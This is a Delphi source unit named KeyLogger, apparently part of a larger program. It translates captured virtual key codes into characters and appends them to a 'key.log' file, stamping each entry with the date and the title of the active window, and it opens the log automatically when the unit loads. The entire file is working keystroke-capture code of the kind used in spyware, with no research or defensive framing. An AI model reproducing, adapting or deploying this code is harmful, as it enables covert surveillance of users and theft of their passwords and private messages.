unit KeyLogger;

interface
uses
  Windows, ShellAPI, Messages, SysUtils, Classes;

procedure ProsesKeyLog(Key: Integer);
procedure OpenLogFile;
procedure CloseLogFile;
function GetKeylogFileName: string;
implementation
uses
  UMain, Utils;

var
  LogStream: TFileStream = nil;
  LastWindowCaption: string = '0205800951-8912282-4457806-10031983';


function GetCurrentWindowCaption: string;
begin
  SetLength(Result, 512);
  SetLength(Result, GetWindowText(GetForegroundWindow, PChar(Result), 512));
end;

function GetKeylogFileName: string;
begin
  Result := GetWorkPath + 'key.log'
end;

procedure OpenLogFile;
var
  Mode: Word;
begin
  if LogStream = nil then
  try
    if FileExists(GetKeylogFileName) then
       Mode := fmOpenReadWrite
    else
      Mode := fmCreate;
    LogStream := TFileStream.Create(GetKeylogFileName, Mode);
    LogStream.Seek(0, soFromEnd);
  except
    LogStream := nil;
  end;
end;

procedure CloseLogFile;
begin
  FreeAndNil(LogStream);
end;

procedure ProsesKeyLog(Key: Integer);

  function GetCharFromVKey(vkey: Word): string;
  var
     keystate: TKeyboardState;
     retcode: Integer;
  begin
     Win32Check(GetKeyboardState(keystate)) ;
     SetLength(Result, 2) ;
     retcode := ToAscii(vkey,
       MapVirtualKey(vkey, 0),
       keystate, @Result[1],
       0) ;
     case retcode of
       0: Result := '';
       1: SetLength(Result, 1) ;
       2: ;
       else
         Result := '';
     end;
  end;

  procedure WriteLog(const S: string);
  begin
    LogStream.Write(PChar(S)^, Length(S));
  end;

begin
  OpenLogFile;
  if LogStream = nil then
    Exit;

  if LastWindowCaption <> GetCurrentWindowCaption then
  begin
    LastWindowCaption := GetCurrentWindowCaption;
    WriteLog(FormatDateTime(sLineBreak + '"#" dd-mm-yyyy @ hh:nn ampm', Now) + ' - ' +
      LastWindowCaption + sLineBreak);
  end;

  WriteLog(GetCharFromVKey(Key));

end;

initialization
  OpenLogFile;
finalization
  CloseLogFile;
end.
